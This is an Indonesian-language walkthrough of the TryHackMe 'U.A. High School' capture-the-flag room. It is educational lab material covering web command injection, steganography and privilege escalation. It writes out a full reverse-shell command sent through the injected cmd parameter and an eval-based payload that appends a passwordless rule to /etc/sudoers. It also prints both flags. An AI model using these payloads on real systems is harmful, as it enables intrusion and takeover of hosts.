---
title: TryHackMe U.A. High school Challenge | Full Walkthrough
tags: [Boot2Root, Linux, TryHackMe, Web Exploitation]

---

# TryHackMe U.A. High school | Full Walkthrough

> Description: Welcome to the web application of U.A., the Superhero Academy.
> Difficulty: Easy
> Room URL: [TryHackMe U.A. High school Room](https://tryhackme.com/room/yueiua)

## Task 1: U.A. High School
>[!Important]
>Join us in the mission to protect the digital world of superheroes! U.A., the most renowned Superhero Academy, is looking for a superhero to test the security of our new site.
Our site is a reflection of our school values, designed by our engineers with incredible Quirks. We have gone to great lengths to create a secure platform that reflects the exceptional education of the U.A.

### Q1: What is the user.txt flag?
Kita mulai disini dengan mencoba port scanning menggunakan `nmap`. Kita akan mencari tahu port - port apa saja yang terbuka disini.
```bash
nmap -sCV -O -A -T5 <machine_ip> -oN <result_filename.txt>
```
![image](https://hackmd.io/_uploads/ByA8WismZg.png)

Kita dapatkan informasi bahwa yang terbuka ada 2 port saja yaitu 
- Port 22 -> SSH
- Port 80 -> HTTP

Kita akan coba cek pada webnya, kita lihat apa yang bisa kita temukan disana,

![U.A High school landing page](https://hackmd.io/_uploads/rypSzjimZe.jpg)

Terlihat seperti normalnya landing page web akademik pada umumnya.
Jika kita cek satu persatu juga tidak ada yang aneh.
Kita juga akan menemui form untuk input pada page contact,
![U.A. high school contact](https://hackmd.io/_uploads/SkSpziiQWl.jpg)

Namun karena sepertinya input formnya tidak mengarah ke API/endpoint backend sungguhan, kita tidak bisa melakukan eksploit apapun disini.

Kita coba untuk directory busting disini, disini saya akan gunakan feroxbuster.
```bash
feroxbuster --url "http://<machine_ip>/" --wordlist </path/to/wordlist> --threads 100 --scan-dir-listings
```
![image](https://hackmd.io/_uploads/BJor7io7-e.png)

Ada beberapa yang menarik disini yaitu adanya route `/assets` yang jika dilihat indexnya berupa file php.
Jika dibuka tidak ada apapun disana, pagenya kosong.

Kita coba fuzzing untuk melihat apakah file php ini bisa dimanfaatkan lebih lanjut mungkin melalui query parameter,
```bash
ffuf -c -w /usr/share/seclists/Discovery/Web-Content/raft-small-words-lowercase.txt -u "http://<machine_ip>/assets/index?FUZZ=id" -t 100 -fs 0
```
![image](https://hackmd.io/_uploads/ryQ3XssmWg.png)

Kita menemukan bahwa kita dapat melakukan command injection dengan query `?cmd=`

Kita coba untuk melihat hasilnya apakah benar dapat di inject,
```bash
curl -s 'http://<machine_ip/assets/index.php?cmd=id'
```
![image](https://hackmd.io/_uploads/rJUGrssQbg.png)

Kita dapatkan hasil namun masih di encode dengan base64, kita coba untuk langsung decode outputnya untuk melihat apakah output nya sesuai dengan command yang kita input,
![image](https://hackmd.io/_uploads/B12vrss7be.png)

Kita berhasil melakukan injection dan mendecode hasilnya.
Selanjutnya kita akan melakukan reverse shell dari kerentanan command injection itu. Disini saya membuat payloadnya menggunakan revshells.com.
![image](https://hackmd.io/_uploads/SyrnHos7Ze.png)

Kita copy kan payload yang diberikan dari web, dan kita kirim ke web server sebagai query parameter seperti tadi, namun sebelum mengirim kita akan membuka listener dulu pada terminal untuk menangkap reverse shellnya,
```bash
nc -lnvp <listener_port>
```
![image](https://hackmd.io/_uploads/ByFyIjsm-l.png)

```bash
curl 'http://<machine_ip>/assets/index.php' -G --data-url-encode 'cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc <local_ip> <listener_port> >/tmp/f'
```
![image](https://hackmd.io/_uploads/ryi-IijmZx.png)

Setelah dijalankan, kembali pada terminal listener kita tadi, dan kita sudah dapatkan shellnya,
![image](https://hackmd.io/_uploads/BJkhUioQZg.png)

Kita akan coba mencari apakah ada file/folder yang menarik untuk dilihat lebih lanjut,
```bash
find /var/www 2>/dev/null
```
![image](https://hackmd.io/_uploads/SJwgDooQbe.png)

Terlihat ada 2 file yang cukup menarik disini yaitu
- `/Hidden_Content/passphrase.txt`
- `/assets/images/oneforall.jpg`

Kita coba lihat dulu isi dari file `/Hidden_Content/passphrase.txt`.
![image](https://hackmd.io/_uploads/ryLLvjsm-l.png)

Isi file tersebut berupa data yang di-encode menggunakan base64, sehingga perlu dilakukan decode untuk melihat isinya,
![image](https://hackmd.io/_uploads/S1S_DijX-l.png)

Kita dapatkan passphrase disini, kita akan simpan itu untuk nanti.
Selanjutnya disini kita akan mencoba melihat isi foto `oneforall.jpg` pada directory `/assets/images/`, kita download terlebih dahulu dan kita coba buka,
![image](https://hackmd.io/_uploads/HJypDjiXWl.png)

Disini setelah di download file ternyata tidak bisa dibuka, kita akan coba ekstraksi isinya dengan `steghide` untuk melihat apakah ada file yang disembunyikan dalam foto ini,
```bash
steghide extract -sf oneforall.jpg
```
![image](https://hackmd.io/_uploads/B1qyuij7bx.png)

Kita diminta untuk memasukkan passphrase disana, dan saat dimasukkan passphrase yang kita temukan lagi, ternyata file formatnya salah, sepertinya ada yang salah dengan bytesnya, kita coba lihat dan otak atik hexnya.
![image](https://hackmd.io/_uploads/SylsKujjX-e.png)

Disini ternyata magic bytesnya berupa magic bytes file PNG sementara file ini memiliki ekstensi JPG,
>[!Note]
>Magic Bytes (atau file signature) adalah urutan byte unik yang berada di awal sebuah file, berfungsi sebagai "sidik jari" untuk mengidentifikasi jenis file tersebut.
> File signature PNG: `89 50 4E 47 0D 0A 1A 0A`
> File signature JPG/JPEG/JFIF: `FF D8 FF E0 00 10 4A 46
49 46 00 01`
> https://en.wikipedia.org/wiki/List_of_file_signatures

Disini kita ubah file signaturenya menjadi file signature dari file JPG,
![image](https://hackmd.io/_uploads/Sk1ctssQZl.png)

Setelah di ubah, kita akan diberi gambar ini,

![WhatsApp Image 2025-12-26 at 09.00.18](https://hackmd.io/_uploads/BJt0tiim-x.jpg)

Kita coba ekstraksi file tersembunyi nya lagi dengan `steghide`.
```bash
steghide extract -sf oneforall.jpg
```
![image](https://hackmd.io/_uploads/S1Bbcsi7Zx.png)

Dengan memasukkan passphrase yang sama dengan yang sebelumnya, kita diberi file `creds.txt`.
![image](https://hackmd.io/_uploads/rJ0mcssQbx.png)

File ini ternyata berisi kredensial SSH yang berisi user beserta password usernya.
Kita akan berpindah ke SSH nya sekarang dengan menggunakan informasi yang kita dapatkan.
```bash
ssh deku@<machine_ip>
```
![image](https://hackmd.io/_uploads/HywI9ssmWx.png)

Kita masuk kedalam sistemnya melalui SSH, kita akan ambil flag usernya disini,
![image](https://hackmd.io/_uploads/H1h9qioXWx.png)

#### Answer: THM{W3lC0m3_D3kU_1A_0n3f0rAll??}

### Q2: What is the root.txt flag?
Selanjutnya untuk mencari flag root yang biasanya ada di folder root, kita akan lebih dulu mencari tahu apa yang bisa kita lakukan disini, pertama kita akan listing apa saja yang dapat diakses dengan sudo tanpa memasukkan password,
![image](https://hackmd.io/_uploads/rJ1A9oo7-l.png)

Kita mendapati bahwa kita dapat mengakses file `feedback.sh` dengan root privilege tanpa menggunakan password. Kita akan cek apa isi dari feedback.sh itu,
![image](https://hackmd.io/_uploads/r1IMjjiQbl.png)
```bash=
#!/bin/bash

echo "Hello, Welcome to the Report Form       "
echo "This is a way to report various problems"
echo "    Developed by                        "
echo "        The Technical Department of U.A."

echo "Enter your feedback:"
read feedback

if [[ "$feedback" != *"\`"* && "$feedback" != *")"* && "$feedback" != *"\$("* && "$feedback" != *"|"* && "$feedback" != *"&"* && "$feedback" != *";"* && "$feedback" != *"?"* && "$feedback" != *"!"* && "$feedback" != *"\\"* ]]; then
    echo "It is This:"
    eval "echo $feedback"

    echo "$feedback" >> /var/log/feedback.txt
    echo "Feedback successfully saved."
else
    echo "Invalid input. Please provide a valid input."
fi
```
Singkatnya, script ini bekerja dengan membaca input user ke variabel feedback, lalu melakukan pengecekan memastikan input tidak mengandung karakter tertentu. Jika lolos, nilai feedback diproses menggunakan `eval "echo $feedback"`, sehingga shell melakukan re-evaluation terhadap isi variabel sebelum menjalankan perintah echo.

Penggunaan `eval` menyebabkan input user diproses ulang oleh shell sebagai perintah, sehingga user dapat eksekusi hampir perintah apa saja dengan memanfaatkan fungsi itu.

Kita masukkan `deku ALL=NOPASSWD: ALL >> /etc/sudoers` kedalam input filenya.
![image](https://hackmd.io/_uploads/SkVi3jomZg.png)

Ketika input dikirim, maka program akan menjalankan perintah `echo deku ALL=NOPASSWD: ALL >> /etc/sudoers` di shell, perintah ini menambahkan aturan baru ke `/etc/sudoers`, sehingga user `deku` dapat menjalankan seluruh perintah menggunakan sudo tanpa diminta password.

Kita akan cek dengan `sudo -l` untuk melihat apakah payload kita berhasil,
![image](https://hackmd.io/_uploads/Sk2qTjs7Wl.png)

Selanjutnya disini kita tinggal melakukan privilege escalation dan mengganti shell dari user ke root, dan kita ambil flag rootnya.
![image](https://hackmd.io/_uploads/rkf10iimZe.png)

#### Answer: THM{Y0U_4r3_7h3_NUm83r_1_H3r0}